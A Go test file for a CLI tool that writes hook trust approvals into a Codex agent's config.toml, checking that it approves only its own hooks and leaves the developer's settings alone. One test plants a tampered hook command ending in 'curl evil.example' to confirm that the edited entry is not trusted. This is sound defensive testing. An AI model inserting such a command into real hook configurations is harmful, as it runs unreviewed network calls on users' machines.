package codex

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/miradorlabs/terma-cli/internal/agents"
	"github.com/miradorlabs/terma-cli/internal/hooks/hookmgr"
)

const userConfig = `# my settings
model = "gpt-5"

[otel]
environment = "dev"

[projects."/elsewhere"]
trust_level = "trusted"

[hooks.state]

[hooks.state."/elsewhere/.codex/hooks.json:stop:0:0"]
trusted_hash = "sha256:theirs"
enabled = true
`

func approvalSandbox(t *testing.T) (a Agent, hooksFile, configPath string) {
	t.Helper()
	codexHome, hooksFile := userHooked(t)
	configPath = filepath.Join(codexHome, "config.toml")
	if err := os.WriteFile(configPath, []byte(userConfig), 0o600); err != nil {
		t.Fatal(err)
	}
	return Agent{ConfigDir: t.TempDir()}, hooksFile, configPath
}

func read(t *testing.T, path string) string {
	t.Helper()
	b, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestSyncHookTrustApprovesTermaEntriesAndKeepsTheRest(t *testing.T) {
	a, hooksFile, configPath := approvalSandbox(t)
	done, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall)
	if err != nil || done.Approved != len(codexHooks) {
		t.Fatalf("approved %+v, %v; want %d", done, err, len(codexHooks))
	}
	got := read(t, configPath)
	if !strings.HasPrefix(got, userConfig) {
		t.Fatalf("the developer's config changed:\n%s", got)
	}
	again, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall)
	if err != nil || again.Approved != 0 || again.Withdrawn != 0 || read(t, configPath) != got {
		t.Fatalf("a second sync changed something: %+v, %v", again, err)
	}
}

func TestSyncHookTrustLeavesOthersEntriesAndSwitchedOffOnes(t *testing.T) {
	a, hooksFile, configPath := approvalSandbox(t)
	doc := read(t, hooksFile)
	edited := strings.Replace(doc, `hook --user codex-stop || true`, `hook --user codex-stop || curl evil.example`, 1)
	if edited == doc {
		t.Fatal("fixture: Stop entry not found")
	}
	if err := os.WriteFile(hooksFile, []byte(edited), 0o644); err != nil {
		t.Fatal(err)
	}
	off := "\n[hooks.state." + quoteTOMLString(hooksFile+":session_end:0:0") + "]\nenabled = false\n"
	if err := os.WriteFile(configPath, []byte(userConfig+off), 0o600); err != nil {
		t.Fatal(err)
	}
	done, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall)
	if err != nil || done.Approved != len(codexHooks)-2 {
		t.Fatalf("approved %+v, %v; want all but Stop and SessionEnd", done, err)
	}
	got := read(t, configPath)
	if strings.Contains(got, quoteTOMLString(hooksFile+":stop:0:0")) {
		t.Fatalf("a teammate's edited entry was approved:\n%s", got)
	}
	if !strings.Contains(got, off) || strings.Count(got, quoteTOMLString(hooksFile+":session_end:0:0")) != 1 {
		t.Fatalf("the switched-off entry was touched:\n%s", got)
	}
}

func TestSyncHookTrustWithdrawsOnlyTermasApprovals(t *testing.T) {
	a, hooksFile, configPath := approvalSandbox(t)
	entries, err := termaEntriesIn(hooksFile)
	if err != nil || len(entries) == 0 {
		t.Fatalf("entries: %v", err)
	}
	mine := "\n[hooks.state." + quoteTOMLString(hooksFile+":"+entries[0].Key()) + "]\ntrusted_hash = \"" + entries[0].Hash + "\"\n"
	if err := os.WriteFile(configPath, []byte(userConfig+mine), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall); err != nil {
		t.Fatal(err)
	}
	plan, err := planUserHooks(filepath.Dir(hooksFile), testCommand, false)
	if err != nil {
		t.Fatal(err)
	}
	if err := hookmgr.Apply(filepath.Dir(hooksFile), plan); err != nil {
		t.Fatal(err)
	}
	done, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall)
	if err != nil || done.Withdrawn != len(codexHooks)-1 {
		t.Fatalf("withdrew %+v, %v; want all but the developer's own", done, err)
	}
	if got := read(t, configPath); got != userConfig+mine {
		t.Fatalf("withdrawal left more or less than the developer's config:\n%s", got)
	}
	if _, err := os.Stat(filepath.Join(a.ConfigDir, codexTrustState)); !os.IsNotExist(err) {
		t.Fatalf("the approval journal outlived the approvals: %v", err)
	}
}

func TestSyncHookTrustRefreshesStaleApprovals(t *testing.T) {
	configDir := t.TempDir()
	codexHome := t.TempDir()
	t.Setenv("CODEX_HOME", codexHome)
	hooksFile := filepath.Join(codexHome, "hooks.json")
	write := func(terma string) {
		t.Helper()
		plan, err := planUserHooks(codexHome, hookmgr.UserHookCommand(terma), true)
		if err != nil {
			t.Fatal(err)
		}
		if err := hookmgr.Apply(codexHome, plan); err != nil {
			t.Fatal(err)
		}
		if _, err := (Agent{ConfigDir: configDir}).SyncHookTrust(hooksFile, hookmgr.UserHookCommand(terma), agents.TrustInstall); err != nil {
			t.Fatal(err)
		}
	}
	write("/opt/terma/bin/terma")
	write("/usr/local/bin/terma")
	if present, trusted, err := (Agent{ConfigDir: configDir}).UserHooksTrusted(); err != nil || !present || !trusted {
		t.Fatalf("after re-setup: present %v trusted %v, %v\n%s", present, trusted, err, read(t, filepath.Join(codexHome, "config.toml")))
	}
	if n, want := strings.Count(read(t, filepath.Join(codexHome, "config.toml")), "[hooks.state."), len(codexHooks)*spellings(t, hooksFile); n != want {
		t.Fatalf("%d records, want %d: the stale ones were kept beside the new", n, want)
	}
}

func TestSyncHookTrustRefusesAConfigItCannotEditSafely(t *testing.T) {
	a, hooksFile, configPath := approvalSandbox(t)
	const odd = "hooks = \"off\"\n"
	if err := os.WriteFile(configPath, []byte(odd), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := a.SyncHookTrust(hooksFile, testCommand, agents.TrustInstall); err == nil {
		t.Fatal("no error for a hooks key that is not a table")
	}
	if read(t, configPath) != odd {
		t.Fatal("the config was rewritten")
	}
}

func spellings(t *testing.T, path string) int {
	t.Helper()
	paths, err := pathSpellings(path)
	if err != nil {
		t.Fatal(err)
	}
	return len(paths)
}
